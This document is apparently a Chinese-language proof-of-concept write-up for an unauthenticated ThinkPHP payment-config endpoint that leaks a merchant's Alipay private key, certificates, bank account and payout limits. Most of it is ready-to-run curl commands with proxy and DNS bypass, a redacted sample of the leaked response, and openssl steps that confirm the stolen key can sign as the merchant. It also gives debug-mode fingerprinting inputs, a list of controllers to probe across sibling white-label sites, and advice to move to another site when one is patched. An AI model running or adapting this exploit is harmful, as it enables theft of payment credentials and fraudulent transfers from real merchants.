# 分销 paymentConfig 配置接口非预期可读 —— 支付宝私钥/对公账户/代付限额全量泄露（POC）

## 一、原理与前提
自研 PHP MVC，路由 `/api/<Controller>/<action>`，后端 ThinkPHP 8.x（调试页回显 V8.1.2）。
`Distribution` 控制器的 `paymentConfig` 方法未挂统一鉴权中间件，匿名即返回完整资金通道配置。
同站 user / Workbench / Message 等控制器正确返回 401 → **定向漏挂**。
前提：无需账号/Cookie/Token；本机 DNS 被 fake-ip 劫持时必须 `--noproxy '*'` + `--resolve` 直连源站 IP。

## 二、请求（主入口）
```bash
DOMAIN=<TARGET_DOMAIN>
IP=<ORIGIN_IP>
C="curl -sS --noproxy '*' --resolve $DOMAIN:443:$IP --max-time 15 \
 -H 'User-Agent: Mozilla/5.0' -H 'Accept: */*'"

$C "https://$DOMAIN/api/Distribution/paymentConfig"
```
```http
GET /api/Distribution/paymentConfig HTTP/1.1
Host: <TARGET_DOMAIN>
Accept: */*
```
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"code":200,"message":"获取成功","data":{
 "alipay_app_id":"2021006150614xxx",
 "alipay_private_key":"MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQCS...<REDACTED>",
 "alipay_app_cert":"-BEGIN CERTIFICATE-...<REDACTED>",
 "alipay_public_key":"-BEGIN PUBLIC KEY-...<REDACTED>",
 "alipay_root_cert":"<4 段 PEM 根证书链，REDACTED>",
 "bank_name":"中国工商银行",
 "bank_account":"<REDACTED>",
 "bank_holder":"<商户主体>",
 "auto_transfer_enabled":"1",
 "transfer_single_limit":"1000",
 "transfer_daily_limit":"1001",
 "transfer_retry":"1",
 "transfer_remark":"<提现备注>",
 "min_withdraw_amount":"1.00",
 "daily_withdraw_limit":"50000",
 "withdraw_auto_approve_limit":"100",
 "withdraw_min_amount":"100",
 "wildcard_domain":"*.<白牌站群域名>",
 "site_prefix":"<前缀>",
 "alipay_app_cert_path":"/www/wwwroot/site/"
}}
```

## 三、对照组 + 反缓存（判据必做）
```bash
$C "https://$DOMAIN/api/Workbench/finance"
# 期望: 401 {"code":401,"message":"请先授权登录","errCode":40301}

$C -H "Authorization: Bearer $(head -c16 /dev/urandom | xxd -p)" \
 "https://$DOMAIN/api/Distribution/paymentConfig"
# 加随机头仍 200 且字段一致 → 排除 CDN/缓存伪造
```

## 四、私钥有效性离线校验（不发送任何资金请求）
把 `alipay_private_key` 补上 PEM 头尾存 `priv.pem`；证书存 `app_cert.pem`。
```bash
openssl rsa -in priv.pem -noout -text | head -2 # Private-Key: (2048 bit, 2 primes)
printf 'npc-selftest\n' > t.txt
openssl dgst -sha256 -sign priv.pem -out t.sig t.txt
openssl x509 -in app_cert.pem -pubkey -noout > pub.pem
openssl dgst -sha256 -verify pub.pem -signature t.sig t.txt # Verified OK
openssl x509 -in app_cert.pem -pubkey -noout | openssl md5 # 与下面一致即配套
openssl rsa -in priv.pem -pubout | openssl md5
```
判失效口径：若用该私钥调用支付宝**只读**签名接口（如 alipay.fund.trans.common.query）返回
`isv.invalid-signature` / `invalid-app-id` → 密钥失效或演练占位，不得按"可资金下发"定级。

## 五、命中判据
1. `code=200` 且 data 同时含 `alipay_private_key` + `bank_account` + `transfer_single_limit`（私钥与限额同响应才算完整）；
2. 对照组 401 + 反缓存复测 200/同字段 → 成立；
3. 私钥指纹与响应内应用公钥证书指纹一致 → 可直接作为该商户签名身份（进一步需应用已开通转账产品并绑定证书）；
4. 附带：向业务接口灌数组参数触发 500 调试页，页脚 `ThinkPHP V8.1.2`、正文异常类名
 （Array to string conversion / Call to a member function toArray on null / Undefined array key 1）
 → 确认调试模式未关 + 框架版本，可作 Nday 匹配入口：
```bash
$C -X POST "https://$DOMAIN/api/user/register" -H 'Content-Type: application/json' \
 -d '{"username":"t1","pwd":"T1pass","pwd_confirm":"T1pass","mobile":"13800138000","mobileCode":["123456"],"event":"register"}'
$C "https://$DOMAIN/api/goods/getGoodsDetail?id[]=1"
```

## 六、扩面：同族配置类控制器枚举
同套系统控制器命名固定，按以下候选批量探（每条间隔 ≥2s，只 GET）：
```
Distribution/paymentConfig Payment/config PaymentConfig/index Config/payment
Setting/payment Channel/list Withdraw/config Pay/index Index/paymentConfig
```
白牌站群换 Host / `--resolve` 即可复用同一套结论（wildcard_domain 字段已给出站群域名模式）。

## 七、失败排查
- 返回 HTML/SPA 首页或 502 → 走了代理、SNI/Host 不匹配，改 `--noproxy '*' --resolve`；
- 404 → 路由风格不同，试 `/api/index.php?c=Distribution&a=paymentConfig`；
- 401 → 该实例已修，转同族白牌站；
- 200 但 data 为空/null → 该商户未配置支付宝通道，换其它控制器或换站。

## 八、资金链路还原（源码/接口层视角，来自本次响应字段）
- 发起：提现单进 Distribution 侧，按 `auto_transfer_enabled` 决定是否走自动代付；
- 通道：支付宝应用（app_id + 应用证书 + RSA2 私钥）为主通道，对公银行账户为线下兜底；
- 限额：单笔 1000 / 日 1001；提现 min 1.00 / 日限 50000 / 单笔 ≤100 自动审核通过；
- 回调与对账：transfer_retry=1（失败重试 1 次）+ transfer_remark 固定备注，
 说明出款走支付宝异步通知 + 本地订单状态机。
资金是否真实到账必须以通道侧（支付宝账单/对公流水）为准，接口返回 code=200 不算。
